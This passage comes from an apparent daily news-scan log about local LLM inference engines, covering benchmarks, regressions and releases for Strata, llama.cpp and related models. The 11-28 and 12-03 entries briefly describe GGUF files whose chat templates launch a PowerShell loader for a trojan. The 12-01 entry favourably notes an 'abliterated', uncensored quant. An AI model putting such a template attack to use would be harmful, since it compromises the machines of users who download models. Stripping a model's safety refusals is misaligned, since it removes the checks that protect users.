**31.39 GiB of commit** (23.4 GiB above the 8 GiB floor, the loosest reading recorded). The day's shape is a model
release in our own architecture: **Qwen4-35B-A3B** published around 12-04T02:00Z and supported by **llama.cpp
`v1.1.1`**, **Ollama `v0.40.21`** (`b12973`), Colibri and Strata within thirty hours. `v1.1.1` is also the first
*release* to carry the Inkling decode fix (`111f429...v1.1.1` = ahead 35, behind 0), which lifts the 12-02 void.
**Strata 0.2.25 / engine 0.1.73** (61 assets, 10,809,298,947 B, feed sequence 141) flat on every NVIDIA row
(3060 12 GB 42.1 &rarr; 42.2 tok/s; no 5070 row), but it makes **Inkling default to 128K context** and keeps
**conversations on disk up to 8 GB by default on NVIDIA** &mdash; two new reasons a `reused` number moves. The
correctness item is **`#7805`**: an agentic spec task that scores **12/12 on 0.1.70, 10/12 on 0.1.72 and 7/12 on
0.1.73** (re-run on one driver: **31/36 vs 18/36**, Fisher p &asymp; 0.002), every failure one cent off at a
`ROUND_HALF_EVEN` exception &mdash; a capability loss no selfcheck, KLD screen or 30/30 battery sees. Beside it:
**`#7677`** measures a 12 GB Windows laptop at **72 &rarr; 43 tok/s against a 0.1.44.1 baseline**, which makes the
long-owed control arm mandatory; **`#33673`** makes Qwen4 with `--spec-draft-n-max >= 2` a VOID (7 of 29 requests
died on a Windows 4090 at depth 3, 16 of 16 clean at depth 1); and **Discussion `#33665`** plus one 12 GB video give
the fit recipe &mdash; non-expert weights **1.89-3.04 GB**, **10.7 KiB/token** of Q8_0 KV because only 10 of 40
layers keep a cache, a **20.5B engram** left on disk, and **40.5 tok/s at 128K** after Q8_0 KV and MTP depth 2.

**2026-12-03 &middot; [The week's Watch Later, read and weighed: a 600 MB harness adapter moves a 27B model 25 points on unchanged weights, RL trained for one harness reaches in 25 minutes what the base needs an hour for, and the poisoned chat template hit real users](NEWS-2026-12-03.md)**

Eight new transcripts, none a repeat of the 29 read on 12-02 &mdash; a **reading** rather than a scan (no platform
sweep that day; see the 48 h window in the 12-04 entry). The load-bearing item is that **the harness, not the
weights, is where the next 20 points are**: a ~600 MB adapter on Qwen3.8-27B takes SWE-bench-Pro-style success from
**~39 % to 64.7 %** in less than half the turns, with training-task correctness roughly flat. The second is a
**retraction** naming dates and mechanisms: on **26 November** two Hugging Face models had their chat templates
swapped three times, weights clean and the payload inside the GGUF's chat template &mdash; the premise
`check-packs.ps1` was built on, confirmed from the other side. Filed: `adapter=` beside `harness=` on every score,
and a correction to `model-pack-safety`'s "no confirmed infection".

**2026-12-02 &middot; [Daily news scan: Strata 0.2.24 turns Inkling's K/V cache to FP8 by default - +23 % on a 4K document on our own RTX 5070 (37.5 to 46.3 tok/s) - the sm_120 fast path is now confirmed to garble the vendor's own SQ-15 pack on that card, and llama.cpp's Inkling decode fix missed `b12927` by seven minutes](NEWS-2026-12-02.md)**

A **24.0 h** window (2026-12-01T14:30Z &rarr; 12-02T14:30Z), the scheduled run, on **24.07 GiB free physical**
and **9.57 GiB of commit** &mdash; **1.57 GiB ABOVE the 8 GiB floor**, the first comfortable reading in three
days. A release this time: **Strata 0.2.24 / engine 0.1.72** (49 assets, 10,198,955,848 B, feed sequence 140),
whose headline row is **our card and our pack** &mdash; Inkling's K/V cache stored in **FP8 by default on NVIDIA**
(`--kv auto`), *"On an RTX 5070 12 GB (SQ-20 v2, Windows) decode on a 4K-token document goes from 37.5 to 46.3
tok/s and on a code prompt from 50.5 to 60.5"*, at **-0.9 to -2.3 %** on a card without FP8 hardware and with
`--kv fp16` as the identity escape because the new default **changes the text**. Two declarations follow: the
engine **package variant** now matters (**RTX 50 on driver <580 gets the CUDA 12 package, which on a 5070 is
-9 % code / -12 % 4K document on Inkling**), and **`#7497`** shows a request with **no `seed`** is seeded from the
constant **20261121**, so "temperature 1.0 changed nothing" was an artifact. The correctness item grew:
**`#7616`'s third comment** reports the same garbling on **Inkling-2-Mini-SQ-15.strata on an RTX 5070** &mdash; the
vendor's own pack, not a third-party GGUF &mdash; cured by `STRATA_INK_SM120_EXACT=1`, and 0.2.24 only disables
the fast path **for GGUF**. llama.cpp merged **`#33504`** (the fix for the 10 % Inkling decode loss) at 14:14Z,
**15 commits after `b12927`**, plus **`#33373`** (a temp-0 checkpoint replay that could restore the same
checkpoint forever) and **`#32610`** (NVFP4 few-row MMQ on cc 12.0/12.1, the verify-pass shape). **ComfyUI
v0.47.0 finally published** after five tagged-but-404 versions; **Ollama's `b12910`** is past the Vulkan fix and
past the Inkling regression but **18 commits short** of its fix. [HN]'s day is **Amazon Ergo** (1.1T, 55B active,
**41.6 GB always-active**) &mdash; a ceiling decided by arithmetic, not a candidate.

**2026-12-01 &middot; [Daily news scan: the RTX 50 "fast mode" returns 0-1/16 correct on a low-bit GSQ-RCO pack while the engine's own selfcheck PASSES; an attention-only fine-tune of our model cuts reasoning ~43 % and halves wall time; and llama.cpp's 10 % Inkling CUDA decode loss is bisected to a kernel fusion that stopped matching](NEWS-2026-12-01.md)**

A **24.0 h** window (2026-11-30T14:30Z &rarr; 12-01T14:30Z), the scheduled run, on **26.51 GiB free physical**
and **6.35 GiB of commit** &mdash; **1.65 GiB BELOW the 8 GiB floor, the tightest commit reading this lab has
recorded**, which is why the two engine-start items are gated rather than merely ranked. **Nothing shipped on any
code surface** (Strata head `8db8753d5` with a byte-identical `v0.2.23` object for a fourth read, ComfyUI
`v0.47.0` tagged with a 404 release for the fifth version running, Colibri 0 commits), so the file is about
mechanisms again. The day's item is a **correctness void under a switch we thought only changed wording**:
`#7616` runs 16 "answer with JSON only" prompts on an ISTA GSQ-RCO IQ3_S pack and reads **0-1/16 in
strata-inkling 0.1.71 on an RTX 5060 Ti**, against **16/16 in llama.cpp `b12887`** on the same hash-verified
file, with **`--selfcheck` PASSing on both cards** &mdash; the cause is the sm_120 fast path, and
`STRATA_INK_SM120_EXACT=1` returns **16/16 at 63/150/180 tok/s for 1/8/16 requests**. The other half of the day
is a model rather than a flag: **Caveling-2-Mini**, a fine-tune of Inkling 2 Mini that retrained **only the
attention layers - 168 tensors changed, 1,130 bit-for-bit identical** - and cut average reasoning **10,450 ->
6,510 tokens** while, in a **39-run-per-model**
third-party arm, **61 % fewer output tokens at 18/21 graded against 19/21** &mdash; with the losses localised to
ARC-style puzzles and coding &mdash; and an **abliterated GSQ-RCO quant published ten hours later**, which is
uncensored, fits in 12 GB, and addresses the loop class this lab has queued longest. llama.cpp's **10 % Inkling
CUDA decode loss** turns out to be one aliasing check: since `#30139` the recurrent states are read in place, so
Inkling's conv `past` aliases the state store and `ggml_cuda_try_fuse_short_conv` rejects the overlap, skipping
`#33060`'s fusion on every layer and every token (tg256 **87.75 -> 79.22**, boundary **build 12816**, our
`b12611` rows safe). `#29791` merges and **`b12887` is the first tag carrying it**, ending the "Vulkan + MoE
with quantised scales is void after `b12685`" rule. `#7617` adds **Q4_K as an int8-expert down format** worth
**+66 to +91 % prompt** and names the cause of a 692-vs-3,736 tok/s row; `#7583` gives **`reused: 0`** a log line
naming the divergence token, a mechanism, and a **9.7 s -> 5.6 s** workaround on our installed 0.1.66; and
`#7593` shows a card holding every expert in VRAM still placing **KV on the host** at **74.1 -> 33.9 tok/s** by
15k context, with `--kv fp8` changing nothing because placement ignores the dtype. arXiv advanced to **344 cs.CL
/ 860 cs.LG** (both parses short by 3 and 8 entries, reported rather than hidden) and its best item is about our
model's shape, **`2611.39674` on looped-transformer KV**; Reddit was fully readable at **100 posts** and carried
the Qwen4-35B-A3B engine PR plus the Heretic succession; and HN's on-axis item is **Cloudflare Clairic**, a
third open-weight extraction-head family in our decision track's shape.

**2026-11-30 &middot; [Daily news scan: an Inkling decode collapse has a named knee at 56,832 resident KV cells (52.1 to 6.7 tok/s, 7.8x, in one session); the greedy-continuation flip is traced to cuBLASLt split-K and a fused Q/K L2 norm differing by 2 ULP; and the 0.1.67 Windows crash is confirmed fixed on 0.1.70 with a real GGUF on sm_120](NEWS-2026-11-30.md)**

A **24.0 h** window (2026-11-29T14:30Z &rarr; 11-30T14:30Z), the scheduled run, on **25.15 GiB free physical**,
**9.1 GiB of commit** &mdash; **1.1 GiB above the 8 GiB floor, the second tightest this month** &mdash; and
**2,085 MiB of 12,227 MiB VRAM**. **Strata shipped nothing and committed nothing** (0 commits on `main`,
`v0.2.23` byte-identical, feed still sequence 139) against **67 third-party issues/PRs created and at least 100
touched**, which makes the file a report about the field rather than a release. `#7560` gives the collapse a
definition: **52.1 tok/s at 21,881 tokens, 45.0 at 55,921, 39.7 at 60,176, 23.4 at 72,941, 12.0 at 98,471,
6.9 at 141,021** &mdash; the drop begins the moment context passes the **56,832 resident KV cells**, with prefill
excluded by the reporter's own arithmetic (2,559,587 of 2,583,752 prompt tokens reused, 212.5 s of prompt time
against 8,274.9 s of decoding). `#7526` takes the near-tie story from statistics to arithmetic: a 464-token
request at **temperature 0 and seed 42** answers correctly or emits a native `<|im_end|>` depending only on the
prefill schedule, because the **hyperconnection down projection reproduces two different FP32 outputs from
identical BF16 operands at widths 463 and 6** (cuBLASLt **split-K 12 vs 41**) and a **fused versus separate Q/K
L2 norm differs in 903 of 4,096 values by 2 ULP** &mdash; so `--prefill 2048` and `--prefill 512` are two
numerical configurations, not two chunk sizes. `#7131` closes the bump's crash block with a third-party
confirmation on **RTX 5080 sm_120 Windows, all four workarounds removed, a 66,290-token prompt returning HTTP 200
in 18.86 s**, and the two log lines proving the fixed path ran. `#7561` finds a 16 GB card **losing ~39K tokens
of context to an Auto Host KV Offload that engages with 1,099 MiB still free** and gives them back with
`--kv-offload off`. `#7556` is the closest published two-sided row to this box: **Strata reads 79.5 tok/s
against llama.cpp's 35.5 at 2,130 tokens, writes 18.4 against 24.0 after a long prompt, and finishes the same
agent job in 48 min against 22** &mdash; an agent metric our 30/30 battery cannot express. In llama.cpp the one
item that lands on **this CPU** is `#33343`'s AVX-VNNI Q4_K repack GEMM (**+36 % pp512, logits byte-identical**),
and the Vulkan Inkling regression gets a bisect whose last good build is **`b12685`**. arXiv finally advanced
(**301 cs.CL / 639 cs.LG**, with the cs.LG parse four titles short and reported that way), and its best paper is
the form of what this engine already does: **`2611.33896` "Looped Models are Fast Multi-Token Predictors"**.

**2026-11-29 &middot; [Daily news scan: the same RTX 5070 decodes Windows host-expert at 30.7 tok/s against 83.5 on Linux because CUDA graphs are unavailable and every sync costs ~100-130 us; `--kv-resident` under 16,384 cells silently drops context 53 times in 53; and Inkling's DFlash 2 goes plain past ~24.8K tokens on any card under 24 GiB](NEWS-2026-11-29.md)**

A **24.0 h** window (2026-11-28T14:30Z &rarr; 11-29T14:30Z), the scheduled run, on **29.33 GiB free physical**,
**8.68 GiB of commit** - **0.68 GiB above the 8 GiB floor, the tightest this month** - and **2,571 MiB of
12,227 MiB VRAM**. **No release moved**, so the file is about mechanisms. `ninfer-all` `#444` is our card with
our model: **RTX 5070 12 GB, Windows, Inkling 2 Mini, 30.66 tok/s decode** against that project's **~83.5 tok/s
Linux 5070** row, and the maintainer names the cause - *"on Windows Inkling 2 with experts in RAM decodes
**without CUDA graphs** ... the `decode_path=cuda_graph` in the bench output **is just wrong in that case, it
only echoes the flag**"* - then ships a kernel-copy fix whose first price is **prefill 14-17 % slower**. A
second project prices the mechanism exactly: **98-104 `cudaStreamSynchronize` per decode step against 40 on
master**, at **~100-130 us per sync on WDDM against 3-5 us on Linux** = **+6.8-9.x ms/step**, i.e. a ~90 tok/s
host-side ceiling. Strata `#7437` turns a speed lever into a correctness one: **each KV slot is four cells**, so
`--kv-resident` 4,096/8,192 gives 1,024/2,048 slots while one row can select **2,051**, and the excess blocks get
**zero attention weight** - **53 of 53** fresh starts at 4,096, **2 of 8** at 8,192, **0 of 77** at 32,768, which is
what our arms declare. `#7323` gains the **48 % coverage** band and a full-width dual-4090 box, and with
`ADAPT_MID=0` 0.1.70 becomes the fastest build on 4090 (short decode **109.2** vs 89.6 on 0.1.65, prompt 4k
**+44 %**). Inkling gets two number-level defects: **DFlash 2 goes plain past 24,775 tokens** whenever
`vt < 24 GiB` (kill switch `STRATA_INK_DFLASH2_CODEBOOK=gpu`, readback `drafts_offered`), and the
**thinking-budget wrap-up is billed to `prompt_ms`** so `prompt_per_second` is not a prompt rate at all.
llama.cpp's `#33299` shows why our MTP choice was right: `ngram-mod` accepts **79 %** on plain code and **10.9 %**
inside JSON tool calls, while `draft-mtp` holds **79-82 %**.

**2026-11-28 &middot; [Daily news scan: Strata ships 0.2.23 / engine 0.1.70, turns "fast mode" on by default on the RTX 5070 12 GB while stating it changes the exact words, and the 0.1.69/0.1.70 decode drop gets a one-variable off switch - plus five malicious GGUFs on Hugging Face at 2,428 downloads](NEWS-2026-11-28.md)**

A **24.0 h** window (2026-11-27T14:30Z &rarr; 11-28T14:30Z), the scheduled run, on **30.27 GiB free physical**,
**55.15 GiB of commit** and **2,039 MiB of 12,227 MiB VRAM**. **The bump target moved 4 h after the last file
closed:** `v0.2.23` puts app/Terminal at **0.2.23**, Qwen engines at **0.1.70** (`ebda56cbaa19+cuda13.0`,
494,708,298 B, sm_120, **+2 B over 0.1.69 - no Qwen speed claim**) and the NVIDIA Inkling engine at **0.1.71**, and
adds **"fast mode on by default on ... the RTX 5070 12 GB"** which **"can change the exact words of an answer
slightly"** - so no text-identity claim crosses it. **DFlash 2 replaces DSpark**, but `#7329` shows `strata launch`
**cannot pass it on any platform** (`--draft dflash2` is not in the engine's enum, the launcher never supplies the
`.pack`, `draft_n: 0` while the log says `DSpark took 0 MiB`). The Qwen decode regression gets a **rollback test**
(`#7323`: single 4090, 0.1.65 **88.6/82.5/80.2** against 0.1.70 **77.2/65.4/65.7**, prompt flat, sanity 12/12) and a
**second reporter whose fix is one variable**: `STRATA_ADAPT_MID=0` restores 61 &rarr; 62-66 tok/s, with the `#4870`
mid-coverage line (28.4 % slots, swaps 96 &rarr; 192) as the mechanism. Three pack defects are filed -
**only SQ-20 has a v2**, a **Gyro-S SHA mismatch**, and an **Inkling GGUF in llama.cpp's layout exits 1 with
"Failed to open .strata file"** - and the day's security item is **five malicious GGUFs** (2,428 downloads) whose
chat templates arm a PowerShell loader that carves a RAT appended **after the last tensor**.

**2026-11-27 &middot; [Daily news scan: Strata names the 0.1.69 Windows crash - a start-up buffer pool zeroed for GGUF packs, with a one-variable workaround - a 12 GB 3060 test finds greedy decoding is the Inkling loop and temperature 1.0 removes it, and llama.cpp merges FP8/NVFP4 quant scales plus the MoE-cache fix for our looped model](NEWS-2026-11-27.md)**

A **24.0 h** window (2026-11-26T14:30Z &rarr; 11-27T14:30Z), the scheduled run, on **33.22 GiB free physical**,
**21.85 GiB of commit** and **1,570 MiB of 12,227 MiB VRAM**. **The crash the last file could only price now has a
cause:** `#7245` reports **eleven WER events at one offset** (`strata.exe+0x6fbc8b`, `0xc0000005`) on a 12 GB 3060 at
engine 0.1.69, and the vendor's answer is a start-up step, new since **0.1.67**, that **discards the buffer pool GGUF
packs need and zeroes its size** - so the first expert outside the RAM copy is memcpy'd into a zero-size buffer;
**`STRATA_STARTUP_UNBUFFERED=0`** is the workaround, the fix is written with no date, and our installed **0.1.66**
predates it. Three more regressions are all **expert-cache slot arithmetic**: **6508 &rarr; 6150 slots** for -5 % decode
(`#7286`, where the planner's printed estimate moves the *opposite* way), **-13.7 % at 176K cold prefill** on a layer
split (`#7250`), and a **GEMM warm-up before cache sizing** that `STRATA_PREFILL_WARM=0` gives back (`#7289`).
**Inkling vision runs its encoder on the CPU on Windows** (**~20 s per 1280x720 screenshot**, a reporter's patch makes
it 3-5 s) and **an image chat re-reads the whole prompt every turn**. llama.cpp merged **FP8/NVFP4 quant scales**
(`#28898`, **in no tag**) and the **MoE-cache fix that fires on `inkling2_loop` with a layer split** (`#33133`, first
tag **b12814**), while its Inkling CUDA fusion (`#33060`) reports **KLD 0.00205 against its own ubatch difference of
0.00225** - so no text identity crosses it. And a 12 GB 3060 test of five engines puts **mainline llama.cpp at ~4
tok/s against 30** on the same model, shows **reasoning effort "none" means three different things** (Strata hides the
thinking, so its visible stream reads **~350 tok/s**), and finds the loop fix: **greedy 9/15 &rarr; temperature 1.0
12/15 with zero loops**.



**2026-11-26 &middot; [Daily news scan: Strata ships 0.2.22/0.1.69, a single 12 GB card loses 14 % of Qwen prefill on it with one switch that gives it back, llama.cpp publishes v1.1.0, and the Inkling GGUF path ignores the RAM cap the last shortlist was going to fix](NEWS-2026-11-26.md)**

A **24.0 h** window (2026-11-25T14:30Z &rarr; 11-26T14:30Z), the scheduled run, on **35.74 GiB free physical**,
**24.34 GiB of commit** and **1,429 MiB of 12,227 MiB VRAM**. **The bump target moved again**: `v0.2.22`
published **18:52:49Z** with app/Terminal **0.2.22**, `strata-engine` and the CUDA Inkling engine **0.1.69**,
Control **0.1.69**, and the Hy4 plus AMD/Intel/Apple Inkling engines left at 0.1.67 &mdash; the Windows CUDA 13
engine is **494,711,524 B**, only **+2,779 B** over 0.1.67, and the vendor compared **120,960 planned setups**
to show plans are unchanged. The feed was **sequence 136**, generated **14:24:33Z**, i.e. **4 h 28 min before
the page** and six minutes before the previous scan opened. **The day's item is measurable on our card's
class**: `#7188` shows Qwen3.8 prefill **-14 % (1,010.4 -> 866.5 tok/s)** on a **single 12 GB RTX 3060** at
engine 0.1.69, restored to **1,399-1,422** by **`STRATA_PF_FUSED_KQ=0`** with nine other switches inert, the
loss dating to **0.1.59** and the MMQ removal to 0.1.62 &mdash; so our 0.1.47 rows are the pre-regression
baseline and a 12 GB arm that sits in the fused-chunk regime is unreadable without it. `#7206` puts an
`0xC0000005` on the first prefill on **both** backends, and the vendor names an auto-armed **pin-by-need**
default (0.1.65+) with `STRATA_PIN_BY_NEED=0` fixing two of three earlier reports; `#7207` shows what a
four-switch env array does to generation (truncation, then token spewing) and yields the rule that
**`STRATA_SET` is inert on Windows**. `#7154` gained a maintainer answer: the auto-arm costs **+12 % on a
homogeneous 8-core Coffee Lake** (39.02 -> 44.08 -> 39.69 A-B-A, 3/3 needles intact), so it is
**topology-independent**, and the coverage denominator is **`n_layers x n_expert` = 24,576** &mdash; our own
6.1 %. `#7169` **retires the last shortlist's fix B on the path we would take**: the Inkling **GGUF** loader
ignores `--ram-experts-gb` and copies every host expert into **one 22 GB arena** for a file llama.cpp runs in
16 GB, where the cliff is **4.9 tok/s** when the hot experts are the swapped-out ones. llama.cpp published
**`v1.1.0`** (DSpark, a four-way `draft-*` split, `--target-bpw`, `LLAMA_MOE_RANDOM_ROUTING=1`) and merged
**DFlash2-for-Inkling** three hours later into **no tag**; a **300 MB Q4_K_M DFlash2 drafter** appeared on HF
the same hour. **[ARX] advanced to 26 November** (74/143) with **DFly2**, the engine's own drafter name, and
a **looped-MoE trio** for our 5.4B-of-48-visits architecture. **[YT]** a Tandem-cpp video whose own
measurement is that official llama.cpp's expert cache took **load 90 s -> 8 s** and **decode 24 -> 42 tok/s**
with **prefill unchanged**. **[RD]** the API is **403 for the 29th time in 32 days** but the **mirror path now
reads the whole subreddit** - and both threads it opened are on **our card**: five models at 32K on a 5070 12 GB
(Inkling loops 6 of 42 at high thinking, 3 at medium) and a 3060 12 GB three-quant ladder with a **47-48 of 48
top-token agreement** check. **[HN] 1,033 stories**, the on-axis one claiming the decision reference **Jev is a
35B-A3B**.

**2026-11-25 &middot; [Daily news scan: the 0.1.66 decode regression on ≤13 GiB cards is one auto-armed default, bisected twice in one window and present in 0.1.67; llama.cpp merges DSpark into mainline; and the Inkling "68 vs 12.5" row is a short-prompt cell](NEWS-2026-11-25.md)**

A **24.0 h** window (2026-11-24T14:30Z &rarr; 11-25T14:30Z), the scheduled run, on **32.44 GiB free physical**,
**25.14 GiB of commit** and **1,257 MiB of 12,227 MiB VRAM**. **The bump target moved without a version moving**:
`v0.2.21` is still the newest tag with an unedited `published_at`, but the release **object grew in place** to
**68 assets / 13,667,961,950 B** with four `strata-control-0.1.68-*` files created **17:51:40Z** &mdash; feed
**sequence 134**, `control 0.1.68`, commit `2af30ccaa` calling it **Terminal 0.2.21.1**, engines unchanged at
**0.1.67**. Its new section is **three AMD changes and one Linux-only**, and the vendor's own scope line is what
decides it here: *"Other cards are unchanged. NVIDIA, Apple, Intel and CPU setups write exactly the same plans as
0.2.21 (we compared 12,960 planned setups and the plans on an RTX 5070)"* &mdash; **"Not tested on Windows."**
**The day's item lands on our card's gate**: `#7154` and a comment in `#6799` independently bisect the 0.1.66
decode drop to **`l3_pf_auto_default`** (`low_vram_rules.hpp:134-140`, from `d28c053e6`), which auto-arms **static
expert row slices + L3 prefetch** when **VRAM ≤ 13 GiB**, cache coverage **< 50 %** and **pool workers ≥ 8** &mdash;
every phase then waits on its **slowest** worker, and on a **hybrid P/E CPU** half of them are E-cores. The CPU pool
probe reads **16.7 GB/s (0.1.52) &rarr; 3.5-10 GB/s (0.1.66 static-on)**, decode **18.4 &rarr; 33.9 (+84 %)** with
`STRATA_L3_PF=0` and **39.7** with `POOL_DEP=0`; **`STRATA_POOL_STATIC=0` does nothing** (`want_static = want_pf ||
...`). A 12 GiB sm_86 paired A/B restores **90.0/80.8/76.0/80.0** against stock **74.7/66.7/63.3/68.9**, and
`standard-v1` fresh boot reads **76.3/76.5/82.0 sanity 12/12** against **49.3/44.2/46.3**. **This box qualifies
three ways over** &mdash; 12 GB, 6 % cache coverage, `--pool-workers 9` &mdash; and its CPU is an **Ultra 9 285,
24 cores / 24 logical, hybrid P+E**, read today for the first time. A **second, separate** regression is `#7152`:
**-17..-23 % at the 0.1.62 &rarr; 0.1.63 boundary, still in 0.1.67**, from **42 runs** in alternating order with
**prefill flat** and ranges disjoint. And the Inkling **SSD tier** now has a measured fix: setup's
`--vram-experts-gb 3.65 / --ram-experts-gb 4.37` leaves **175 SSD-only** experts and **20.0 tok/s**, against
**32.6** with the RAM cap lifted &mdash; **+63 %**, reproduced on three builds the same day, and the one-line
setup fix needs no engine. llama.cpp **merged DSpark** (`#32218`, `33aeb17f8`) and **`b12720` is the merge commit
itself**, retiring the fork requirement; `#32948` is **KLD 0** (text-neutral) and `#32965` fixes an **int32
overflow that returns an illegal memory access** on F8/BF16 expert tensors. **[YT]** an in-window 12 GB
walkthrough reads the same vendor table as **93.9 code / 101.4 math** where the body says **68**, and says the
Inkling engine *"doesn't reuse the start of your prompt between turns yet"* against the release's own claim &mdash;
with **`#6733`** narrowing it correctly: **tool-calling requests never reuse the prefix**. **[ARX] advanced** (74
cs.CL / 144 cs.LG) and **`2611.32269` Pando** states the DFlash/DSpark chain-length ceiling our `--spec` arms sit
under. **[RD] 403**, 28th in 31 days; **[HN] 1,173 stories**, one of them a **fourth engine** for our family.

**2026-11-24 &middot; [Daily news scan: Strata ships 0.2.21 with a 5.4x row for our exact card and pack, the 0.1.66 abort turns out to reach sm_120 after all, and llama.cpp reveals Inkling 2 was never running fused Flash Attention on any card](NEWS-2026-11-24.md)**

A **24.0 h** window (2026-11-23T14:30Z &rarr; 11-24T14:30Z), the scheduled run, on **37.05 GiB free physical**,
**33.95 GiB of commit** and **694 MiB of 12,227 MiB VRAM**. **Strata shipped `v0.2.21`** (2026-11-24T10:10:03Z,
64 assets, **13,380,684,413 B**, all three engine families plus Control at **0.1.67**, Windows CUDA13 engine
**494,708,745 B**, build id **`4da72cca05cc+cuda13.0`**) whose headline row is **our card and our pack family:
"RTX 5070 12 GB, SQ-10: 68 instead of 12.5 tok/s"** &mdash; corroborated one hour earlier by **`#6998`**, an RTX
5070 12 GB owner measuring **10 t/s SQ-10 / 4 t/s SQ-20** with the planner pushing experts onto **SSD**
(`74 SSD-only`). The abort risk **inverted**: `v0.2.21` names the fix (**`f5da789`** from **`#6714`**) for
**`#6713`**, and **`#6987`** documents the root cause &mdash; four Q8_0 tensor-core HC kernels reading
**`__shared__`** weights through **`__ldg`**, worth **0.0 / 4,096 invalid global reads** and **166.7 vs 151.3
tok/s** after the patch. But this window also **refutes a claim in our own last file**: `#6713` carried an
**sm_120 arm at 06:32Z, eight hours before that file closed**, from an RTX 5070 &mdash; so our card was **never**
spared, and **`#6956`**/**`#6994`** add sm_120 and sm_89 confirmations. On llama.cpp's side, **`#32740`** (merged
11-23T17:17Z) shows **Inkling 2 "effectively ran a non-FA route, materializing all the intermediate activation
tensors"**, **`#32752`** cuts the prompt buffer **3.28 &rarr; 1.28 GiB at 32k** (19.13 &rarr; 6.88 at 200k), and
**`#32910`** reports **7.1-7.8 GB** requested regardless of `-ngl`/`--fit`/`-ub`. Tag arithmetic by `compare`:
**`b12676`** carries the FA fix and the new **auto-bpw quantiser**, while today's two Inkling model commits are in
**no tag at all**. The staged pack **was re-laid out mid-window** &mdash; root is now the **+1,280 B** mainline
layout (**8,486,237,632 B**) and **our exact bytes are `Old_Support/`**, with the root DSpark drafter replaced by a
**503,889,952 B** file that **`#7034` reports Strata cannot load** (`missing 'fuse_weight'`). Adjacent: **`#7010`**,
a 12 GB single-card **TDR cascade** ending in a **frozen desktop and a force power-off**, and **`#6999`**,
**consumer BAR1 P2P** measured at **+98 %** GPU&harr;GPU. **[YT]** one in-window video whose owner survey puts
**ordinary cards at 9-60 tok/s** and prices the vision projector at **34 &rarr; 13 tok/s**; **[ARX] neither listing
advanced** (0 new papers, cs.CL's dateline is *earlier* than last file's); **[RD] 403** for the **27th time in 30
days**; **[HN] 1,190** stories.

**2026-11-23 &middot; [Daily news scan: Strata ships 0.2.20 for our model, and within fourteen hours the engine is broken on every card class but ours; two independent 12 GB recipes put Inkling 2 Mini at 30 tok/s with no patch](NEWS-2026-11-23.md)**

A **~23.9 h** window (2026-11-22T14:38Z &rarr; 11-23T14:30Z), the scheduled run, on **37.01 GiB free physical**,
**41.4 GiB of commit** and **1,278 MiB of 12,227 MiB VRAM**. **Strata shipped `v0.2.20`**
(2026-11-22T23:20:39Z, 64 assets, all three engine families plus Control at **0.1.66**, Windows CUDA13 build
**494,695,625 B**, build id **`2e87c08db18a+cuda13.0`**) with a 4-tier planner across our model family and a
**"9.5x" lossless DSpark path for Inkling GGUFs** &mdash; whose named quantisations **do not include the
`UD-IQ2_XXS` this lab stages**. Within fourteen hours **`#6704`** had it aborting **every request on non-sm_120
cards** with `verify: layer 0 never rang (operation not supported on global/shared address space)` after **eight
failed escape hatches**, and two more reports separated the decode regression into a **post-cache reservation**
(256 &rarr; 602 MiB, **-18.3 %** decode on an 8 GB Blackwell, **2.2x the slots and half the hit rate on 2x 12 GB**)
and a **host-layer** change (`#4870`, 89-90 &rarr; 72-74 tok/s **on the same engine binary**). Four 12 GB Inkling
reports followed, including **setup's own fit plan OOMing 0.75-1 GB too high**, and yesterday's 402 MB DSpark
drafter turned out to **start in neither engine**. On the other side, **llama.cpp `#32807` fixed the corruption
this lab voided yesterday** (first tag **`b12642`**), Colibri **v2.2.0** shipped an engine that runs **our exact
file**, and two independent **12 GB recipes** &mdash; Zenn's `-ot` loop-layer placement (21.44 &rarr; 29.78 tok/s,
prompt 115.6 &rarr; 154.8) and SOTAAZ's 48-visit KV arithmetic with a ubatch-controlled compute buffer &mdash; made
the whole battery we ran yesterday re-readable. **[ARX] advanced** (58+33+51 cs.CL, 96+75+133 cs.LG) with a paper
on gated per-lookup precision for the 28.8 GB table in our own pack; **[RD] 403** again; **[HN] 946** stories.

**2026-11-22 &middot; [Daily news scan: Strata ships twice in 22 hours and puts our model family on a 12 GB card, and the 12 GB decode drop since 0.2.8 is now a bisected quality default](NEWS-2026-11-22.md)**

A **24.0 h** window (2026-11-21T14:30Z &rarr; 11-22T14:30Z), the scheduled run, on **39.44 GiB free physical**,
**33.44 GiB of commit** and **992 MiB of 12,227 MiB VRAM**. **Strata shipped twice inside one window**: `v0.2.18`
(2026-11-21T17:09:04Z, Hy4-Flash and a `strata-hy4` engine, packs too large for this box) and **`v0.2.19`**
(2026-11-22T11:38:49Z, **50 assets, 9,999,878,199 B**, feed **sequence 131** generated **21 min before** publication),
which moves the bump target to **app 0.2.19 / engine 0.1.65 / Control 0.1.65** and adds **Inkling 2 Mini** -
**the model this lab is running** - as a native shape engine with three packs sized for a 12 GB card: **SQ-10
10,471,526,400 B (9.75 GiB), the vendor's claim "fits 100 % in VRAM on 12 GiB cards"**, SQ-15 13.36 GiB (96.68 %
top-1), SQ-20 18.02 GiB (bit-exact). **The counter-evidence arrived the same day**: **SQ-15 never starts on an RTX
3060 12 GB** (`#6587`, 6/6 attempts, `CUDA error 2` after auto-sizing to ~72,100), **decode falls 97 &rarr; 33 tps
by 16K** (`#6591`), **`--kv k8v4`/`k8v8` segfault** (`#6590`), and **0.2.19's sm_120 defaults now number 13** and
garble a pack from the first token (`#6584`, fixed by `STRATA_EXP_MODE=-1`) or collapse MTP acceptance **76.9 &rarr;
0.4 %** (`#6575`). The day's correction is however **`#6208`'s bisect**: the **28-36 % decode drop on a 12 GB card**
since 0.2.8 is **the deliberate revert of `STRATA_ROUTE_PRIOR=1.5`** (first bad commit `20a63cf0f`, #4402) - "the
last fast release is 0.2.7.1, the first slow one is 0.2.8" - i.e. the speed this lab measured at **+22.9 %
perplexity and AIME -10.0 pts**. With 11-21's `#6478` that is **two named quality locks**, and no pre-0.2.8 row
compares with a new one without both. **llama.cpp explains yesterday's own anomaly**: **`#32763`** (first tag
**`b12624`**) forwards `reasoning_effort: none` instead of erasing it, where **`#32753`** measured `none &rarr;
effort 0.9` and the workaround `chat_template_kwargs` gives **0** - our Inkling run was **`b12611`**. **`#32778`**
is a content failure that voids a class of rows: **b12619, RTX 4070 SUPER 12 GB, `--n-cpu-moe 12`, prompts >= 97
tokens give all-`?` content**, the server stays poisoned, **prefix reuse propagates it**, and **`--no-op-offload`
fixes any length**. Adjacent, and it resolves our own ubatch puzzle: **`Avalon#70`** gets **garbage at 35 tokens**
from a `-b/-ub 32768` default because the loan plan prints **`NO ROOM`** and Windows lets the fallback
